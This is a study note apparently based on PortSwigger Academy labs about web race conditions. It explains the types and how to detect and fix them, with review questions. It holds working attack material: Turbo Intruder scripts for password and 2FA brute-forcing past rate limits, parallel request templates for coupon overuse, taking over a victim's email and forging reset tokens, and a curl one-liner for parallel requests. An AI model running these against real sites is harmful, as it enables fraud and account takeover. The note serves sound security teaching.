# Race conditions

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Race conditions*

Placeholders: `TARGET` is the vulnerable site and `VICTIM` is another user. You need Burp 2023.9 or later to send requests in parallel.

## Description

The application processes several requests at once over the same data, without protecting it. Between checking something and saving the result there is a **race window**, often of milliseconds, in which the state is not yet consistent.

A single request may pass through hidden intermediate states (**sub-states**). A race condition attacks one of them.

| Type | What collides | Example |
| --- | --- | --- |
| Limit overrun | The same request, many times | Using a coupon 20 times |
| Multi-endpoint | Two different endpoints | Adding to the cart while paying |
| Single-endpoint | Same endpoint, different values | Two email changes at once |
| Partial construction | An object not finished yet | Confirming an account before its token exists |
| Time-sensitive | Not a real race | Two tokens generated from the same timestamp |

## How to detect it

The methodology has three steps:

1. **Predict.** Is the function critical? Do two requests change the **same record**? If each one changes a different record, there is no collision.
2. **Probe.** Send the group in sequence to learn the normal behaviour. Then send it in parallel. Any difference is a clue: another response, another email, another final state.
3. **Prove.** Remove the unnecessary requests and repeat it.

**Good candidates:** coupons, gift cards, withdrawals, votes, invitations, attempt limits, email change, password reset, registration, 2FA.

**In Burp Repeater:** create a group of tabs and choose *Send group in parallel*. With HTTP/2, Burp uses the single-packet attack, which completes 20-30 requests at the same instant and removes network jitter. With HTTP/1 it synchronizes the last byte.

| Problem | Solution |
| --- | --- |
| The first request always takes longer | Warm up the connection with a `GET /` first |
| Responses arrive one after another | Session lock (typical of PHP): use a different session for each request |
| One endpoint is much faster | Repeat the fast one many times, or trigger the rate limit to delay it |
| It works only sometimes | Normal: automate several attempts |

## How to fix or prevent it

1. **Make state changes atomic**, using the database's own transactions and locks.
2. Add **uniqueness constraints** as a second barrier.
3. Do not mix data from different stores, and do not use the session to protect limits in the database.
4. Update session variables all at once, not one by one.
5. Generate tokens with a secure random generator, never from the time.
6. In some designs, avoid server-side state (for example with JWT), knowing its own risks.

Vulnerable:

```python
if not coupon.used:
    apply_discount(order)
    coupon.used = True
    coupon.save()
```

Fixed, where only one request can change the row:

```python
rows = db.execute(
    "UPDATE coupons SET used = TRUE WHERE id = ? AND used = FALSE", (coupon_id,)
).rowcount
if rows == 1:
    apply_discount(order)
```

Run both operations in the same transaction, so the coupon is not lost if the discount fails.

## Techniques and payloads

### 1. Exceed a limit

**When:** something can be used only once.

**Identify:** in sequence, the second request fails. In parallel, several succeed.

```http
POST /cart/coupon HTTP/2
Host: TARGET
Cookie: session=SESSION

csrf=TOKEN&coupon=PROMO20
```

Duplicate the tab about 20 times in a group and send it in parallel. In Burp Professional, the custom action *Trigger race condition* does it with one click.

Lab: Limit overrun race conditions (Apprentice)

### 2. Bypass an attempt limit

**When:** the failure counter is updated after checking the password.

**Identify:** in parallel, more attempts than allowed get the normal error before the block appears.

Turbo Intruder, with the password list on the clipboard and `%s` in the request:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for password in wordlists.clipboard:
        engine.queue(target.req, password, gate='1')
    engine.openGate('1')

def handleResponse(req, interesting):
    table.add(req)
```

It also works for 2FA codes.

Lab: Bypassing rate limits via race conditions (Practitioner)

### 3. Two different endpoints

**When:** one request validates and confirms, and another can change the same data in between.

**Identify:** both use the same session or record, such as the cart.

```text
Tab 1:  POST /cart           itemId=1&quantity=1     (expensive item)
Tab 2:  POST /cart/checkout
```

Start with a cheap item in the cart that you can pay for, and send both in parallel.

Lab: Multi-endpoint race conditions (Practitioner)

### 4. One endpoint, two values

**When:** the application keeps a single pending value and sends an email in the background.

**Identify:** send several changes in parallel and compare the recipient with the address in the message body. If they do not match, there is a collision.

```text
Tab 1:  POST /profile/email    email=me@example.net
Tab 2:  POST /profile/email    email=VICTIM@example.com
```

The goal is to receive in your inbox the confirmation link for the other address.

Lab: Single-endpoint race conditions (Practitioner)

### 5. Object under construction

**When:** a record is created first, and its token or key is filled in later.

**Identify:** find a way to send an empty value that the server accepts. An empty string may be blocked, but not an empty array:

```text
POST /confirm?token= HTTP/2        ->  Forbidden
POST /confirm?token[]= HTTP/2      ->  Invalid token: Array
```

Send one registration and many confirmations per attempt:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for attempt in range(20):
        gate = str(attempt)
        engine.queue(target.req, 'User' + gate, gate=gate)
        for i in range(50):
            engine.queue(CONFIRM_REQUEST, gate=gate)
        engine.openGate(gate)

def handleResponse(req, interesting):
    table.add(req)
```

Mark the username with `%s` in the base request. `CONFIRM_REQUEST` is a string with the complete confirmation request.

Other ways to send an empty value: `null` in JSON, or `param[key]` in Ruby on Rails.

Lab: Partial construction race conditions (Expert)

### 6. Tokens generated from the time

**When:** a token has a fixed length, changes every time, and may be a hash of the time.

**Identify:** request two resets in parallel **from two different sessions**. If both emails contain the same token, time is the only variable.

```text
Tab 1 (session A):  POST /forgot-password    username=me
Tab 2 (session B):  POST /forgot-password    username=VICTIM
```

Use the token you receive with the other username.

Lab: Exploiting time-sensitive vulnerabilities (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### More targets

- Withdrawals and transfers between your own accounts.
- Free trials and referral rewards.
- Inviting more members than the plan allows.
- Accepting the same invitation twice, or accepting while it is being cancelled.
- Issuing an OAuth code or refresh token twice.
- Deleting a user or role while it performs an action.

### Quick check without Burp

```bash
seq 20 | xargs -P20 -I{} curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -b 'session=SESSION' -d 'coupon=PROMO20' https://TARGET/cart/coupon
```

It is less precise than the single-packet attack. A negative result here does not rule anything out.

### Confirm the final state

Several `200` responses do not prove anything. Check the balance, the number of orders or the rows created. That is the evidence for the report.

### Look for it in source code

Suspicious patterns: `if` followed by a separate `UPDATE`, `get_or_create` without a unique index, `balance = balance - x` computed in the application, and locks held only in memory when there are several servers.

### Be careful on real targets

Parallel requests can leave inconsistent data or real charges. Use your own accounts, small amounts and few requests, and tell the client.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Does a database transaction always prevent a race condition?</summary>

No. At *read committed*, a common default, two transactions can read the same value before either one writes. The solution is a condition in the write itself (`WHERE used = FALSE`), a row lock, a unique constraint, or serializable isolation with retries.

</details>

<details>
<summary>What problem does the single-packet attack solve?</summary>

Network jitter. Several HTTP/2 requests are sent almost complete, and one packet carries the last fragment of all of them. They finish arriving together, so only the server's internal timing remains.

</details>

<details>
<summary>The requests are sent in parallel but processed one after another. What may be happening?</summary>

The framework may lock the session, as PHP does with its default session handler. Using a different session for each request removes that lock. A sequential result with one session therefore does not prove that the function is safe.

</details>

<details>
<summary>Why does a lock in application memory fail in production?</summary>

It protects only one process. With several workers or servers, each one has its own lock. The control must be in the resource they share, normally the database. A distributed lock also needs care: if it expires during a slow operation, two processes may believe they hold it.

</details>

## References

- [Smashing the state machine: The true potential of web race conditions](https://portswigger.net/research/smashing-the-state-machine)
